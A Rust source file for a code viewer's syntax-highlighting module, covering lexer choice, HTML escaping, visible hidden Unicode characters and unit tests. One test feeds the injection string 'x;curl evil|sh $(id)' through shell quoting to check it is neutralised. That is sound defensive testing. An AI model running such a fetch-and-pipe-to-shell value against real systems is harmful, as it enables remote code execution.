// SPDX-FileCopyrightText: 2026 Erich Seifert <dev@erichseifert.de>
// SPDX-License-Identifier: AGPL-3.0-or-later
//! Syntax highlighting with rubricator (Pygments' lexers, compiled to
//! Rust): classed HTML (no inline styles), one string per source line.
//! Lexing takes time linear in the code on any input; callers still cap
//! the input size and run this on a blocking thread with a timeout.

use std::borrow::Cow;

use rubricator::Lexer;

/// Class prefix of highlighted spans, before Pygments' short token class
/// (`hl-kd`, `hl-s2`).
pub const CLASS_PREFIX: &str = "hl-";

/// The language shown for code that isn't highlighted.
const PLAIN_TEXT: &str = "Plain Text";

/// Highlighted code: one HTML fragment per line (without the newline).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Highlighted {
    pub lines: Vec<String>,
    /// The language, by Pygments' name ("Rust"); "Plain Text" when unknown.
    pub language: String,
}

/// The lexer for the file at `path` with contents `text`: by its name as
/// Pygments picks it, which asks the code when several languages share an
/// extension (`.pl` is Perl or Prolog, `.m` MATLAB or Objective-C), else
/// by the interpreter of a `#!` first line.
fn lexer_for(path: &str, text: &str) -> Option<Lexer> {
    let name = path.rsplit('/').next().unwrap_or(path);
    (!name.is_empty())
        .then(|| Lexer::for_filename_and_code(name, text))
        .flatten()
        .or_else(|| shebang(text.lines().next().unwrap_or("")))
}

/// The lexer for a script's interpreter (`#!/usr/bin/env python3`,
/// `#!/bin/sh -e`), if rubricator has one.
fn shebang(line: &str) -> Option<Lexer> {
    let line = line.strip_prefix('\u{feff}').unwrap_or(line);
    let mut words = line.strip_prefix("#!")?.split_ascii_whitespace();
    let mut program = words.next()?.rsplit('/').next()?;
    if program == "env" {
        // `env -S python3 -u`, `env LANG=C bash`
        program = words.find(|w| !w.starts_with('-') && !w.contains('='))?;
    }
    // `python3.12` as `python3`, then `python`.
    let base = program.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    let alias = match base {
        "node" | "nodejs" | "deno" | "bun" => "javascript",
        "dash" | "ash" | "mksh" => "bash",
        "runghc" | "runhaskell" => "haskell",
        other => other,
    };
    Lexer::by_name(program).or_else(|| Lexer::by_name(alias))
}

/// Writes HTML lines from pieces of text, each piece in one class (or
/// none): a piece that spans lines is closed at each line's end and opened
/// again on the next, so every line is well-formed on its own.
#[derive(Default)]
struct LineWriter {
    lines: Vec<String>,
    current: String,
}

impl LineWriter {
    fn push(&mut self, class: &str, text: &str) {
        for (i, piece) in text.split('\n').enumerate() {
            if i > 0 {
                self.lines.push(std::mem::take(&mut self.current));
            }
            if piece.is_empty() {
                continue;
            }
            if class.is_empty() {
                escape(piece, &mut self.current);
            } else {
                self.current.push_str("<span class=\"");
                self.current.push_str(CLASS_PREFIX);
                self.current.push_str(class);
                self.current.push_str("\">");
                escape(piece, &mut self.current);
                self.current.push_str("</span>");
            }
        }
    }

    fn finish(mut self) -> Vec<String> {
        self.lines.push(self.current);
        self.lines
    }
}

fn escape(s: &str, out: &mut String) {
    use slath_core::hidden_chars::Piece;
    slath_core::hidden_chars::split(s, |p| match p {
        Piece::Text(t) => {
            for c in t.chars() {
                match c {
                    '&' => out.push_str("&amp;"),
                    '<' => out.push_str("&lt;"),
                    '>' => out.push_str("&gt;"),
                    '"' => out.push_str("&quot;"),
                    '\'' => out.push_str("&#39;"),
                    c => out.push(c),
                }
            }
        }
        Piece::Hidden(c) => out.push_str(&revealed(c)),
    });
}

/// The marker that shows a hidden character in highlighted HTML.
const HIDDEN: &str = "<span class=\"hidden-char\"";

/// A hidden character, shown and never applied.
fn revealed(c: char) -> String {
    let name = slath_core::hidden_chars::name(c);
    format!("{HIDDEN} title=\"Hidden character {name}\">[{name}]</span>")
}

/// Plain (escaped, unhighlighted) lines, e.g. after a highlighting timeout.
#[must_use]
pub fn plain(text: &str) -> Highlighted {
    Highlighted {
        lines: text
            .lines()
            .map(|l| {
                let mut s = String::new();
                escape(l, &mut s);
                s
            })
            .collect(),
        language: PLAIN_TEXT.to_owned(),
    }
}

/// Calls `f` with the pieces of `text` in order, each with its token's
/// short class (empty for plain text), so that the pieces make up `text`
/// exactly. The lexer drops a byte order mark and the line ends at the
/// start and the end, and reads a lone carriage return as a line end:
/// those stay plain pieces where they are. False (and `f` has seen part
/// of the text) if the tokens don't match the text.
pub(crate) fn tokens(lexer: Lexer, text: &str, mut f: impl FnMut(&'static str, &str)) -> bool {
    // As a space, a carriage return keeps every byte where it is.
    let lexed: Cow<'_, str> = if text.contains('\r') {
        Cow::Owned(text.replace('\r', " "))
    } else {
        Cow::Borrowed(text)
    };
    let body = lexed.strip_prefix('\u{feff}').unwrap_or(&lexed);
    let start = lexed.len() - body.trim_start_matches('\n').len();
    f("", text.get(..start).unwrap_or_default());
    let mut pos = start;
    for (token, piece) in lexer.highlight(&lexed).iter() {
        let end = pos + piece.len();
        if lexed.get(pos..end) != Some(piece) {
            return false;
        }
        let class = match standard(token.short_name()) {
            "w" => "",
            class => class,
        };
        f(class, text.get(pos..end).unwrap_or_default());
        pos = end;
    }
    f("", text.get(pos..).unwrap_or_default());
    true
}

/// Highlights `text` for the file at `path`. Falls back to plain text when
/// no lexer fits the file. The lines are those of `str::lines`, whatever
/// the lexer makes of blank lines at the ends, a byte order mark, or
/// carriage returns.
#[must_use]
pub fn highlight(path: &str, text: &str) -> Highlighted {
    let lines: Vec<&str> = text.lines().collect();
    let Some(lexer) = lexer_for(path, text) else {
        return plain(text);
    };
    if lines.is_empty() {
        return plain(text);
    }
    let shown = lines.join("\n");
    let mut out = LineWriter::default();
    if !tokens(lexer, &shown, |class, piece| out.push(class, piece)) {
        return plain(text);
    }
    Highlighted {
        lines: out.finish(),
        language: lexer.name().to_owned(),
    }
}

/// A code block of a rendered document, by the language its author named
/// (Pygments' names and aliases): the contents of its `code` element,
/// escaped, with each token in a classed span. None if no lexer knows the
/// language.
pub(crate) fn code_block(language: &str, code: &str) -> Option<String> {
    let lexer = Lexer::by_name(language.trim())?;
    let mut out = String::with_capacity(code.len() * 2);
    let ok = tokens(lexer, code, |class, piece| {
        if class.is_empty() {
            escape(piece, &mut out);
        } else {
            out.push_str("<span class=\"");
            out.push_str(CLASS_PREFIX);
            out.push_str(class);
            out.push_str("\">");
            escape(piece, &mut out);
            out.push_str("</span>");
        }
    });
    ok.then_some(out)
}

/// Shell commands for people to copy, highlighted as Bash with the code
/// view's classes and escaped; escaped plain text if the lexer fails.
#[must_use]
pub fn shell(commands: &str) -> String {
    code_block("bash", commands).unwrap_or_else(|| {
        let mut out = String::with_capacity(commands.len());
        escape(commands, &mut out);
        out
    })
}

/// The standard short class of a token's short class: a lexer's own
/// subtype adds `-` and the rest of its name to its nearest standard type
/// (`s-Multiline`, `nb-Clef`), and is shown as that type, as Pygments'
/// styles show it unless they name it. So the style sheet needs no list
/// of subtypes.
fn standard(short: &str) -> &str {
    short.split('-').next().unwrap_or(short)
}

/// Pygments' standard short token classes (`pygments.token.STANDARD_TYPES`
/// without plain text).
const SHORT_TOKENS: &[&str] = &[
    "bp", "c", "c1", "ch", "cm", "cp", "cpf", "cs", "dl", "err", "esc", "fm", "g", "gd", "ge",
    "ges", "gh", "gi", "go", "gp", "gr", "gs", "gt", "gu", "il", "k", "kc", "kd", "kn", "kp", "kr",
    "kt", "l", "ld", "m", "mb", "mf", "mh", "mi", "mo", "n", "na", "nb", "nc", "nd", "ne", "nf",
    "ni", "nl", "nn", "no", "nt", "nv", "nx", "o", "ow", "p", "pm", "py", "s", "s1", "s2", "sa",
    "sb", "sc", "sd", "se", "sh", "si", "sr", "ss", "sx", "vc", "vg", "vi", "vm", "w", "x",
];

/// The classes of a highlighted span from a document (Pygments' short
/// token classes, with or without `hl-`), each as its standard type behind
/// `hl-`; other classes, such as docutils' own (`pre`, `ln`), go. None if
/// none is left.
pub(crate) fn token_classes(value: &str) -> Option<String> {
    let short = |c: &str| {
        let mut parts = c.split('-');
        let head = parts.next().unwrap_or_default();
        SHORT_TOKENS.contains(&head)
            && parts
                .all(|p| (1..=20).contains(&p.len()) && p.bytes().all(|b| b.is_ascii_alphabetic()))
    };
    let mut classes: Vec<String> = Vec::new();
    for c in value
        .split_ascii_whitespace()
        .map(|c| c.strip_prefix(CLASS_PREFIX).unwrap_or(c))
        .filter(|c| short(c))
    {
        let class = format!("{CLASS_PREFIX}{}", standard(c));
        if !classes.contains(&class) {
            classes.push(class);
        }
    }
    (!classes.is_empty()).then(|| classes.join(" "))
}

/// Marks character ranges of a highlighted line: `ranges` are
/// `(start, end)` positions in the line's text (characters, before
/// escaping), sorted and apart. Each range is wrapped in `open` …
/// `close`; where a range crosses a highlighting span, it's closed before
/// the span's tag and opened again after it with `reopen`, so the HTML
/// stays well-formed. A revealed hidden character counts as one character.
#[must_use]
pub fn emphasize(
    html: &str,
    ranges: &[(usize, usize)],
    open: &str,
    reopen: &str,
    close: &str,
) -> String {
    let mut out = String::with_capacity(html.len() + ranges.len() * 32);
    let mut pos = 0usize;
    let mut next = 0usize;
    let mut inside = false;
    let mut started = false;
    let mut rest = html;
    while !rest.is_empty() {
        // One unit: a tag, a revealed hidden character, an entity, or a char.
        let (unit, is_text) = if rest.starts_with(HIDDEN) {
            let end = rest
                .find("</span>")
                .map_or(rest.len(), |e| e + "</span>".len());
            (&rest[..end], true)
        } else if rest.starts_with('<') {
            let end = rest.find('>').map_or(rest.len(), |e| e + 1);
            (&rest[..end], false)
        } else if rest.starts_with('&') {
            let end = rest.find(';').map_or(1, |e| e + 1);
            (&rest[..end], true)
        } else {
            let len = rest.chars().next().map_or(1, char::len_utf8);
            (&rest[..len], true)
        };
        rest = &rest[unit.len()..];
        if !is_text {
            if inside {
                out.push_str(close);
                inside = false;
            }
            out.push_str(unit);
            continue;
        }
        while next < ranges.len() && ranges[next].1 <= pos {
            next += 1;
            started = false;
        }
        let in_range = next < ranges.len() && ranges[next].0 <= pos && pos < ranges[next].1;
        if in_range && !inside {
            out.push_str(if started { reopen } else { open });
            inside = true;
            started = true;
        }
        out.push_str(unit);
        pos += 1;
        if inside && next < ranges.len() && pos >= ranges[next].1 {
            out.push_str(close);
            inside = false;
        }
    }
    if inside {
        out.push_str(close);
    }
    out
}

#[cfg(test)]
mod tests {
    #[test]
    fn shell_commands_highlight_without_errors() {
        let quoted = crate::shell_quote("x;curl evil|sh $(id) 'q'");
        let html = shell(&format!(
            "git fetch origin {quoted} && \\\ngit switch {quoted}\n# resolve the conflicts, then: git add <files>"
        ));
        assert!(!html.contains("hl-err"), "{html}");
        assert!(
            html.contains("<span class=\"hl-c1\">#") || html.contains("<span class=\"hl-c\">#"),
            "{html}"
        );
        assert!(html.contains("&lt;files&gt;"), "{html}");
        // An unquoted metacharacter is still escaped, never markup.
        assert!(!shell("echo <b>").contains("<b>"));
    }

    use super::*;

    /// The text of highlighted HTML: tags dropped, entities decoded.
    fn text_of(html: &str) -> String {
        let mut out = String::new();
        let mut tag = false;
        for c in html.chars() {
            match c {
                '<' => tag = true,
                '>' => tag = false,
                c if !tag => out.push(c),
                _ => {}
            }
        }
        out.replace("&lt;", "<")
            .replace("&gt;", ">")
            .replace("&quot;", "\"")
            .replace("&#39;", "'")
            .replace("&amp;", "&")
    }

    fn balanced(lines: &[String]) {
        for l in lines {
            assert_eq!(
                l.matches("<span").count(),
                l.matches("</span>").count(),
                "{l}"
            );
        }
    }

    #[test]
    fn highlights_with_classes_only() {
        let h = highlight("src/main.rs", "fn main() {\n    let s = \"<b>\";\n}\n");
        assert_eq!(h.language, "Rust");
        assert_eq!(h.lines.len(), 3);
        assert!(
            h.lines[0].starts_with(r#"<span class="hl-k">fn</span>"#),
            "{:?}",
            h.lines
        );
        assert!(h.lines[1].contains("&lt;b&gt;"), "{:?}", h.lines);
        assert!(h.lines[1].contains(r#"class="hl-s""#), "{:?}", h.lines);
        assert!(!h.lines.concat().contains("style="));
        balanced(&h.lines);
    }

    #[test]
    fn lines_match_the_source() {
        // Blank lines at both ends, CRLF, a byte order mark, a lone CR,
        // and a comment over several lines.
        let src = "\u{feff}\n\n/* a\r\n b */\r\nlet x = 'c';\rlet y = 1;\n\n\n";
        let h = highlight("x.rs", src);
        assert_eq!(h.language, "Rust");
        let want: Vec<&str> = src.lines().collect();
        assert_eq!(h.lines.len(), want.len(), "{:?}", h.lines);
        for (html, line) in h.lines.iter().zip(&want) {
            assert_eq!(&text_of(html), line, "{html}");
        }
        balanced(&h.lines);
        // The comment is one token, opened again on its second line.
        assert!(
            h.lines[3].starts_with(r#"<span class="hl-cm">"#),
            "{:?}",
            h.lines
        );
        assert!(
            h.lines[4].contains(r#"<span class="hl-kd">let</span>"#),
            "{:?}",
            h.lines
        );
        assert!(highlight("x.rs", "").lines.is_empty());
    }

    #[test]
    fn languages_by_name_and_shebang() {
        let lang = |p: &str, t: &str| highlight(p, t).language;
        assert_eq!(lang("web/app.ts", "let a = 1;"), "TypeScript");
        assert_eq!(lang("Dockerfile", "FROM x"), "Docker");
        assert_eq!(lang("Cargo.toml", "[a]"), "TOML");
        assert_eq!(
            lang("bin/run", "#!/usr/bin/env python3\nprint(1)"),
            "Python"
        );
        assert_eq!(
            lang("bin/run", "#!/usr/bin/env -S python3.12 -u\n"),
            "Python"
        );
        assert_eq!(lang("hook", "#!/bin/sh -e\nexit 0"), "Bash");
        assert_eq!(lang("cli", "#!/usr/bin/env node\n"), "JavaScript");
        assert_eq!(lang("cli", "\u{feff}#!/bin/bash\n"), "Bash");
        // A file name wins over the first line; no lexer is plain text.
        assert_eq!(lang("a.rs", "#!/bin/sh\n"), "Rust");
        assert_eq!(lang("notes.unknownext", "#!\n"), "Plain Text");
        assert_eq!(lang("notes", "#!\n"), "Plain Text");
    }

    #[test]
    fn shared_extensions_pick_the_language_by_its_code() {
        let lang = |p: &str, t: &str| highlight(p, t).language;
        assert_eq!(lang("a.pl", "use strict;\nmy $x = 1;\n"), "Perl");
        assert_eq!(
            lang("a.pl", "parent(tom, bob).\nanc(X, Y) :- parent(X, Y).\n"),
            "Prolog"
        );
        assert_eq!(lang("f.m", "function y = f(x)\n  y = x;\nend\n"), "Matlab");
        assert_eq!(
            lang(
                "f.m",
                "#import <Foundation/Foundation.h>\n@interface A : NSObject\n@end\n"
            ),
            "Objective-C"
        );
        assert_eq!(lang("x.inc", "<?php\necho $x;\n"), "PHP");
        assert_eq!(
            lang("x.inc", "#declare R = 1;\nsphere { <0,0,0>, R }\n"),
            "POVRay"
        );
        assert_eq!(lang("k.cl", "(defun sq (x) (* x x))\n"), "Common Lisp");
        // Pygments gives OpenCL kernels in `.cl` files to Visual Prolog
        // too: Slath picks as Pygments does, not better.
        assert_eq!(
            lang(
                "k.cl",
                "implement main\n    open core\nclauses\n    run() :- succeed.\nend implement main\n"
            ),
            "Visual Prolog"
        );
    }

    #[test]
    fn languages_beyond_the_most_used_highlight() {
        let lang = |p: &str, t: &str| highlight(p, t).language;
        assert_eq!(lang("Main.hs", "main = pure ()\n"), "Haskell");
        assert_eq!(
            lang("bin/x", "#!/usr/bin/env runghc\nmain = pure ()\n"),
            "Haskell"
        );
        assert_eq!(lang("lib/a.ex", "defmodule A do\nend\n"), "Elixir");
        assert_eq!(lang("infra/main.tf", "variable \"x\" {}\n"), "Terraform");
        assert_eq!(lang("refs.bib", "@article{a, title = {T}}\n"), "BibTeX");
        for (name, code) in [
            ("haskell", "main = pure ()"),
            ("elixir", "defmodule A do\nend"),
            ("objective-c", "@interface A : NSObject\n@end"),
            ("postgresql", "SELECT \"Name\" FROM t; -- x"),
            ("http", "GET / HTTP/1.1\nHost: example.org"),
            ("smarty", "{if $x}<b>{$x}</b>{/if}"),
            ("psql", "postgres=# SELECT 1;\n ?column?"),
        ] {
            let html = code_block(name, code).unwrap_or_default();
            assert!(html.contains("class=\"hl-"), "{name}: {html}");
        }
    }

    #[test]
    fn unknown_files_are_plain_and_escaped() {
        let h = highlight("notes.unknownext", "<script>x</script>\n");
        assert_eq!(h.language, "Plain Text");
        assert_eq!(h.lines, vec!["&lt;script&gt;x&lt;/script&gt;"]);
    }

    #[test]
    fn hostile_input_stays_linear_and_escaped() {
        // Unclosed constructs over many lines.
        let src = format!("{}\n", "\"<x>/* '".repeat(20_000));
        let h = highlight("a.js", &src);
        assert_eq!(h.lines.len(), 1);
        assert!(!h.lines[0].contains("<x>"));
        assert_eq!(text_of(&h.lines[0]), src.trim_end());
    }

    #[test]
    fn trojan_source_is_visible() {
        let h = highlight("a.rs", "let x = \"\u{202e}abc\";\n");
        assert!(h.lines[0].contains("[U+202E]"), "{:?}", h.lines);
        let p = highlight("a.txt", "a\u{2066}b\n");
        assert!(p.lines[0].contains("[U+2066]"), "{:?}", p.lines);
    }

    #[test]
    fn zero_width_and_tag_characters_are_visible() {
        let h = highlight("a.rs", "let ig\u{200b}nore = \"say\u{e0068}\";\n");
        assert!(h.lines[0].contains("[U+200B]"), "{:?}", h.lines);
        assert!(h.lines[0].contains("[U+E0068]"), "{:?}", h.lines);
        assert!(
            h.lines[0].contains("Hidden character U+200B"),
            "{:?}",
            h.lines
        );
        // Emoji that use joiners stay as they are.
        let e = highlight("a.txt", "\u{1f468}\u{200d}\u{1f469}\n");
        assert!(!e.lines[0].contains("[U+"), "{:?}", e.lines);
    }

    #[test]
    fn emphasis_wraps_text_and_splits_at_spans() {
        use super::emphasize;
        let m = |h: &str, r: &[(usize, usize)]| emphasize(h, r, "<ins>", "<ins>", "</ins>");
        assert_eq!(m("abcdef", &[(1, 3)]), "a<ins>bc</ins>def");
        assert_eq!(
            m("abcdef", &[(0, 1), (5, 6)]),
            "<ins>a</ins>bcde<ins>f</ins>"
        );
        // Across a span boundary: closed before the tag, reopened after.
        assert_eq!(
            m(r#"ab<span class="hl-x">cd</span>ef"#, &[(1, 5)]),
            r#"a<ins>b</ins><span class="hl-x"><ins>cd</ins></span><ins>e</ins>f"#
        );
        // Entities count as one character.
        assert_eq!(m("a&lt;b", &[(1, 2)]), "a<ins>&lt;</ins>b");
        // The first piece may differ (a screen-reader prefix).
        assert_eq!(
            emphasize("a<b>c</b>", &[(0, 2)], "<ins>P:", "<ins>", "</ins>"),
            "<ins>P:a</ins><b><ins>c</ins></b>"
        );
        // A revealed hidden character is one character.
        let h = super::highlight("x.txt", "a\u{202E}b").lines[0].clone();
        let e = m(&h, &[(2, 3)]);
        assert!(e.ends_with("<ins>b</ins>"), "{e}");
        assert_eq!(m("", &[(0, 1)]), "");
    }

    #[test]
    fn emphasis_keeps_highlighted_text() {
        let h = super::highlight("x.rs", "let x = \"a<b\";").lines[0].clone();
        let e = super::emphasize(&h, &[(8, 13)], "<ins>", "<ins>", "</ins>");
        let strip = |s: &str| {
            let mut out = String::new();
            let mut tag = false;
            for c in s.chars() {
                match c {
                    '<' => tag = true,
                    '>' => tag = false,
                    c if !tag => out.push(c),
                    _ => {}
                }
            }
            out
        };
        assert_eq!(strip(&e), strip(&h));
        assert_eq!(e.matches("<ins>").count(), e.matches("</ins>").count());
    }

    #[test]
    fn only_pygments_token_classes_pass() {
        assert_eq!(token_classes("kd"), Some("hl-kd".to_owned()));
        assert_eq!(token_classes("hl-s2 nb"), Some("hl-s2 hl-nb".to_owned()));
        // A lexer's own subtypes are shown as their standard type.
        assert_eq!(token_classes("s-Multiline"), Some("hl-s".to_owned()));
        assert_eq!(
            token_classes("hl-nb-Clef nb k-Word"),
            Some("hl-nb hl-k".to_owned())
        );
        // docutils' own classes and anything else go.
        for other in ["pre", "ln", "docutils literal", "evil", "hl-pre", "kd-1"] {
            assert_eq!(token_classes(other), None, "{other}");
        }
    }
}
